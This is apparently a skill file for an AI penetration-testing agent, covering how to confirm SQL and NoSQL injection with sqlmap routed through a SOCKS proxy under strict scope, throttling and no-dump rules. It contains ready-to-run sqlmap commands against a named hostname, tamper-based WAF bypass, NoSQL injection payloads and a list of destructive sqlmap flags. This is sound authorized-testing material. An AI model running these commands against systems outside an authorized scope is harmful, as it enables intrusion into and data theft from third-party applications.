---
name: injection-sqlmap
description: Invoke this skill to test an in-scope web app for SQL injection (and related server-side injection) with sqlmap routed through the per-task SOCKS egress proxy — confirming an injectable parameter and proving it with the least intrusive technique, never dumping whole databases or running destructive/stacked queries.
---

# injection-sqlmap: confirm SQL injection safely through the scoped proxy

SQL injection is still a top-impact class, but sqlmap's defaults are loud and can be destructive.
This skill runs it **narrowly**: confirm one injectable parameter, identify the DBMS, and prove
impact with a single bounded read — no mass extraction, no writes.

## Boundaries (read first — non-negotiable)

- **Authorized, in-scope target only.** Confirm RoE permits active injection testing; record it.
- **No destructive or stacked queries.** Never `--os-shell`, `--os-pwn`, `--sql-shell` with
  writes, `--file-write`, or stacked `;`-queries. No `DELETE`/`UPDATE`/`DROP`.
- **Prove, don't loot.** Stop at: injectable param + DBMS + **one** bounded read proving access
  (e.g. `current_user()`, `version()`, or a single-row `COUNT(*)` of one sensitive table). Do
  **not** `--dump` tables of real data; if a count is insufficient, retrieve one non-PII cell.
- **Throttle.** Low threads, delay between requests; respect the target noise governor.

## Egress — sqlmap must go through the proxy

sqlmap is an HTTP client and honours the proxy env, but be explicit so DNS resolves remotely and
every request is audited. Address the target by **hostname** ([[socks-egress-recon]]).

```sh
# derive the SOCKS endpoint from ALL_PROXY; sqlmap via --proxy (socks5h = remote DNS)
sqlmap --proxy="$ALL_PROXY" --batch --random-agent --threads=2 --delay=1 \
  -u "https://smgeo.com.br/api/orders?id=1001"
# If raw-TCP wrapping is ever needed for a helper, use px; sqlmap itself does not need px.
```

## Step 1 — Target the right parameters

Map the surface first with [[api-recon]]; prioritise parameters that reach a query: ids, filters,
sort/order, search, auth fields. Pass an authenticated session where the sink is behind login
(`--cookie`, or `-H 'Authorization: Bearer …'`). If the edge blocks probes, get the request
shape through first with [[waf-bypass-tamper]] (sqlmap `--tamper=` for encoding, one at a time).

## Step 2 — Confirm, minimally

```sh
# level/risk kept low; let sqlmap detect the technique and DBMS, no dumping
sqlmap --proxy="$ALL_PROXY" --batch --random-agent --threads=2 --delay=1 \
  --level=2 --risk=1 -u "https://smgeo.com.br/api/orders?id=1001" -p id \
  --technique=BEUT --current-user --current-db --dbs
```

Use `--technique=BEUT` (Boolean, Error, Union, Time) — it deliberately **excludes** stacked
queries (`S`), so sqlmap never executes a second `;`-separated statement. A confirmed injection
reports the technique, the DBMS, and the payload.

## Step 3 — Bounded impact proof

```sh
# one bounded read — prove reach without exfiltrating real data
sqlmap --proxy="$ALL_PROXY" --batch -u "https://smgeo.com.br/api/orders?id=1001" -p id \
  --technique=BEUT --sql-query="SELECT current_user()"
# count only, never a full dump:
#   --sql-query="SELECT COUNT(*) FROM users"
```

## Other injection classes

The same discipline applies to NoSQL (`{"$ne":null}`, `[$gt]=`), command injection (out-of-band
callback, never a destructive command), and ORM/LDAP injection — confirm with a benign oracle,
prove with one bounded read, hand structural parser disagreements to [[http-smuggling-recon]].

## Write-back

- **Finding** (`report_finding`): confirmed injection — the injectable parameter, technique, DBMS,
  the sqlmap payload, and the single bounded-read evidence (e.g. `current_user`, a count), with
  impact conservative ("blind boolean SQLi in `id`; read access to app DB confirmed; not dumped").
  Proof basis `executed-live`. Distinct parameters = separate findings. See [[finding-evidence]].
- **Fact** (`record_fact`): parameters tested clean (with technique/level/risk used, so coverage
  is explicit), WAF interference, and partial/time-based-only leads. Source `tool_output`.
- Tag with [[mitre-attack-mapping]] — T1190 *Exploit Public-Facing Application*.
